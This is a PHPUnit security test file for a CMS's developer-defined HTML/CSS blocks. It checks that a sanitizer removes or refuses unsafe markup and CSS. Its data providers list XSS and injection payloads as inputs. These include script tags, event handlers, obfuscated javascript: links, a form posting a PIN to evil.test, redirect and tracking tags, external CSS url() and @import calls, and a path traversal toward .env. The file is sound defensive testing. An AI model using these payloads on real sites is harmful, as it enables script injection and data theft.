<?php

namespace Tests\Feature;

use App\Models\BlockDefinition;
use App\Models\BlockVersion;
use App\Models\Media;
use App\Models\Page;
use App\Models\Section;
use App\Support\CustomBlockSanitizer;
use App\Support\PageCopier;
use PHPUnit\Framework\Attributes\DataProvider;

/** Developer HTML/CSS blocks, safety rules and rendering. */
class CustomBlockSecurityTest extends CmsTestCase
{
    private const FIELDS = [
        ['key' => 'judul', 'label' => 'Judul', 'type' => 'text'],
        ['key' => 'isi', 'label' => 'Isi', 'type' => 'rich'],
        ['key' => 'tautan', 'label' => 'Tautan', 'type' => 'link'],
        ['key' => 'i1', 'label' => 'Gambar', 'type' => 'image'],
    ];

    private const TEMPLATE = '<article class="promo" data-reveal data-reveal-delay="200"><h2>[[judul]]</h2><div class="isi">[[isi]]</div>'
        .'<img src="[[i1]]" alt="[[i1.alt]]"><a class="tombol" href="[[tautan]]">Lihat</a></article>';

    private const CSS = '.promo { color: #1b75bc } & { padding: 2rem } .promo:hover h2, .isi p { text-decoration: underline }'
        .' @media (max-width: 767px) { .promo h2 { font-size: 1.5rem } } .bg { background: url("/storage/media/a.jpg") }';

    /** @return array<string, array{string, list<string>}> payload => strings that must not survive */
    public static function htmlAttacks(): array
    {
        return [
            'script' => ['<p>a</p><script>alert(1)</script>', ['<script', 'alert(1)']],
            'event handler' => ['<img src="/storage/a.jpg" onerror="alert(1)">', ['onerror', 'alert']],
            'disguised javascript link' => ['<a href="&#106;avascript:alert(1)">x</a>', ['javascript', 'alert', 'href']],
            'plain javascript link' => ['<a href="JaVaScRiPt:alert(1)">x</a>', ['javascript', 'alert']],
            'svg onload' => ['<svg onload="alert(1)"><circle r="5"/></svg>', ['<svg', 'onload']],
            'form to another site' => ['<form action="https://evil.test/steal"><input name="pin"><button>Kirim</button></form>', ['<form', '<input', '<button', 'evil.test']],
            'base tag' => ['<base href="https://evil.test/"><a href="/x">x</a>', ['<base', 'evil.test']],
            'meta refresh' => ['<meta http-equiv="refresh" content="0;url=https://evil.test">', ['<meta', 'evil.test']],
            'iframe' => ['<iframe src="https://evil.test"></iframe>', ['<iframe', 'evil.test']],
            'style attribute' => ['<div style="position:fixed;inset:0;z-index:99999">Login</div>', ['style=', 'fixed']],
            'tracking image' => ['<img src="https://evil.test/pixel.png">', ['evil.test', '<img']],
            'protocol-relative image' => ['<img src="//evil.test/pixel.png">', ['evil.test']],
            'style element' => ['<style>body{display:none}</style><p>x</p>', ['<style', 'display:none']],
            'object/embed' => ['<object data="x.swf"></object><embed src="x.swf">', ['<object', '<embed']],
            'link stylesheet' => ['<link rel="stylesheet" href="https://evil.test/x.css">', ['<link', 'evil.test']],
        ];
    }

    #[DataProvider('htmlAttacks')]
    public function test_dangerous_html_is_removed(string $payload, array $mustNotSurvive): void
    {
        $clean = (new CustomBlockSanitizer)->html($payload);

        foreach ($mustNotSurvive as $needle) {
            $this->assertStringNotContainsStringIgnoringCase($needle, $clean, "payload: {$payload}");
        }
    }

    public function test_layout_html_survives_and_removals_are_reported(): void
    {
        $sanitizer = new CustomBlockSanitizer;
        $clean = $sanitizer->html('<section id="top" class="hero" data-reveal data-reveal-duration="1000"><h2>Judul</h2><div class="garis"></div>'
            .'<figure><img src="/assets/a.png" alt="A" loading="lazy"><figcaption>Foto</figcaption></figure>'
            .'<a href="https://contoh.test" target="_blank">Luar</a><a href="tel:024123">Telepon</a></section>');

        $this->assertStringContainsString('<section id="xb-top" class="hero" data-reveal="" data-reveal-duration="1000">', $clean, 'ids are prefixed');
        $this->assertStringContainsString('<div class="garis"></div>', $clean, 'empty decorative elements stay');
        $this->assertStringContainsString('<img src="/assets/a.png" alt="A" loading="lazy">', $clean);
        $this->assertStringContainsString('rel="noreferrer noopener"', $clean);
        $this->assertStringContainsString('href="tel:024123"', $clean);

        $report = $sanitizer->htmlReport('<p onclick="x()">a</p><script>b()</script><div style="color:red">c</div>');
        $this->assertEqualsCanonicalizing(['<script>', 'p onclick', 'div style'], $report['removed']);

        // The profile's extra attributes must not leak into the other HTML profiles.
        $this->assertSame('<p>x</p>', clean('<p data-reveal>x</p>'));
        $this->assertSame('<p>x</p>', clean('<p data-reveal>x</p>', 'block'));
    }

    /** @return array<string, array{string}> */
    public static function cssAttacks(): array
    {
        return [
            'style breakout' => ['.a{color:red}</style><script>alert(1)</script>'],
            'import' => ['@import url("https://evil.test/x.css"); .a{color:red}'],
            'external url' => ['.a{background:url(https://evil.test/track.png)}'],
            'protocol-relative url' => ['.a{background:url(//evil.test/t.png)}'],
            'path traversal url' => ['.a{background:url(/storage/../../.env)}'],
            'escaped url' => ['.a{background:u\72l(https://evil.test/t.png)}'],
            'image-set' => ['.a{background-image:image-set("https://evil.test/t.png" 1x)}'],
            'fixed overlay' => ['.a{position:fixed;inset:0;z-index:99999}'],
            'fixed hidden in comment' => ['.a{position:/**/fixed}'],
            'body selector' => ['body{display:none}'],
            'html selector' => ['html .a{color:red}'],
            'root selector' => [':root{--x:1}'],
            'has selector' => ['&:has(~ section input[value^="a"]){color:red}'],
            'font-face' => ['@font-face{font-family:x;src:url(https://evil.test/f.woff)}'],
            'keyframes' => ['@keyframes revealIn{from{opacity:0}}'],
            'nested rule' => ['.a{color:red; .b{color:blue}}'],
            'expression' => ['.a{width:expression(alert(1))}'],
            'htc behavior' => ['.a{behavior:url(/storage/x.htc)}'],
            'binding' => ['.a{-moz-binding:url(/storage/x.xml#x)}'],
            'unclosed comment' => ['.a{color:red} /* .b{color:blue}'],
            'unbalanced braces' => ['.a{color:red'],
            'too large' => [str_repeat('.a{color:red}', 3000)],
        ];
    }

    #[DataProvider('cssAttacks')]
    public function test_dangerous_css_is_refused(string $css): void
    {
        $sanitizer = new CustomBlockSanitizer;

        $this->assertNotSame([], $sanitizer->cssErrors($css));
        $this->expectException(\InvalidArgumentException::class);
        $sanitizer->scopeCss($css, 'xb-test');
    }

    public function test_accepted_css_is_scoped_under_the_block(): void
    {
        $sanitizer = new CustomBlockSanitizer;

        $this->assertSame([], $sanitizer->cssErrors(self::CSS));
        $scoped = $sanitizer->scopeCss(self::CSS, 'xb-promo');

        $this->assertStringContainsString('.xb-promo .promo {color: #1b75bc}', $scoped);
        $this->assertStringContainsString('.xb-promo {padding: 2rem}', $scoped);
        $this->assertStringContainsString('.xb-promo .promo:hover h2, .xb-promo .isi p {', $scoped);
        $this->assertStringContainsString("@media (max-width: 767px) {\n  .xb-promo .promo h2 {font-size: 1.5rem}", $scoped);
        $this->assertSame(0, preg_match('/(^|\})\s*\.(?!xb-promo)/', $scoped), 'no selector escapes the root class');
        $this->assertSame([], $sanitizer->cssErrors('.expression-box, .element-list { scroll-behavior: smooth; overscroll-behavior: contain }'), 'ordinary words are not refused');
    }

    public function test_field_definitions_and_placeholders_are_checked(): void
    {
        $sanitizer = new CustomBlockSanitizer;

        $this->assertSame([], $sanitizer->fieldErrors(self::FIELDS));
        $this->assertCount(4, $sanitizer->fieldErrors([
            ['key' => 'Judul', 'type' => 'text'],
            ['key' => 'foto', 'type' => 'image'],
            ['key' => 'i2', 'type' => 'text'],
            ['key' => 'x', 'type' => 'php'],
        ]));
        $this->assertSame(['harga'], $sanitizer->unknownPlaceholders(self::TEMPLATE.'[[harga]]', self::FIELDS));
    }

    private function customBlock(string $status = 'published', bool $current = true, bool $custom = true): BlockDefinition
    {
        $definition = BlockDefinition::create(['key' => 'promo-2027', 'name' => 'Promo', 'category' => 'Developer', 'is_custom' => $custom, 'is_active' => true]);
        BlockVersion::create([
            'block_definition_id' => $definition->id, 'version' => '1.0.0', 'view' => 'sections.custom.block',
            'schema_json' => ['fields' => self::FIELDS], 'defaults_json' => ['judul' => 'Judul bawaan'],
            'template_html' => self::TEMPLATE, 'template_css' => self::CSS, 'status' => $status, 'is_current' => $current,
        ]);

        return $definition;
    }

    private function place(Page $page, BlockDefinition $definition, array $content, int $order = 1): Section
    {
        return Section::create([
            'page_id' => $page->id, 'key' => 'promo-'.$order, 'label' => 'Promo', 'view' => 'sections.custom.block',
            'schema' => ['fields' => self::FIELDS], 'content' => $content, 'is_active' => true, 'sort_order' => $order,
            'block_definition_id' => $definition->id, 'block_key' => $definition->key,
        ]);
    }

    private function newPage(): Page
    {
        $page = PageCopier::create('Promo', 'promo-dev');
        $page->update(['is_active' => true]);

        return $page;
    }

    public function test_a_published_block_renders_editor_values_escaped_inside_its_frame(): void
    {
        $page = $this->newPage();
        $definition = $this->customBlock();
        $media = Media::where('mime', 'like', 'image/%')->firstOrFail();
        $this->place($page, $definition, [
            'judul' => 'Bunga <script>alert(1)</script> 6%',
            'isi' => '<p>Halo <strong>nasabah</strong></p><img src=x onerror=alert(2)><script>alert(3)</script>',
            'tautan' => 'javascript:alert(4)',
            'i1' => $media->id,
        ]);
        $this->place($page, $definition, ['tautan' => '/kontak'], 2);

        $html = $this->get('/promo-dev')->assertOk()->getContent();

        $this->assertStringContainsString('<section id="promo-1" class="xb-frame">', $html);
        $this->assertStringContainsString('<div class="xb-promo-2027"><article class="promo" data-reveal="" data-reveal-delay="200">', $html);
        $this->assertStringContainsString('Bunga &lt;script&gt;alert(1)&lt;/script&gt; 6%', $html);
        $this->assertStringContainsString('<p>Halo <strong>nasabah</strong></p>', $html);
        $this->assertStringNotContainsString('alert(2)', $html);
        $this->assertStringNotContainsString('alert(3)', $html);
        $this->assertStringNotContainsString('alert(4)', $html);
        $this->assertStringContainsString('<img src="'.parse_url($media->url(), PHP_URL_PATH).'"', $html, 'image path without a host');
        $this->assertStringContainsString('<h2>Judul bawaan</h2>', $html, 'missing values fall back to the defaults');
        $this->assertStringContainsString('href="/kontak"', $html);

        $this->assertSame(1, substr_count($html, '.xb-frame{'), 'frame CSS once per page');
        $this->assertSame(1, substr_count($html, '.xb-promo-2027 .promo {color: #1b75bc}'), 'block CSS once per page');
        $this->assertLessThan(strpos($html, '</head>'), strpos($html, '.xb-promo-2027 .promo {'), 'block CSS sits in the head');

        $this->assertContains($page->title.' › Promo', $media->usedIn(), 'image fields count as media usage');
    }

    public function test_drafts_old_versions_and_non_custom_blocks_render_nothing(): void
    {
        foreach ([['draft', true, true], ['published', false, true], ['published', true, false]] as $i => [$status, $current, $custom]) {
            BlockDefinition::where('key', 'promo-2027')->delete();
            Page::where('slug', 'promo-dev')->delete();
            $page = $this->newPage();
            $this->place($page, $this->customBlock($status, $current, $custom), ['judul' => 'Tidak tampil']);

            $html = $this->get('/promo-dev')->assertOk()->getContent();
            $this->assertStringNotContainsString('Tidak tampil', $html, "case {$i}");
            $this->assertStringNotContainsString('xb-frame', $html, "case {$i}");
        }
    }

    public function test_css_changed_outside_the_checks_is_dropped_at_render_time(): void
    {
        $page = $this->newPage();
        $definition = $this->customBlock();
        $definition->currentVersion->update(['template_css' => '.promo{color:red}</style><script>alert(9)</script>']);
        $this->place($page, $definition, ['judul' => 'Tetap tampil']);

        $html = $this->get('/promo-dev')->assertOk()->getContent();

        $this->assertStringContainsString('Tetap tampil', $html);
        $this->assertStringNotContainsString('alert(9)', $html);
        $this->assertStringNotContainsString('.xb-promo-2027 .promo', $html);
    }
}
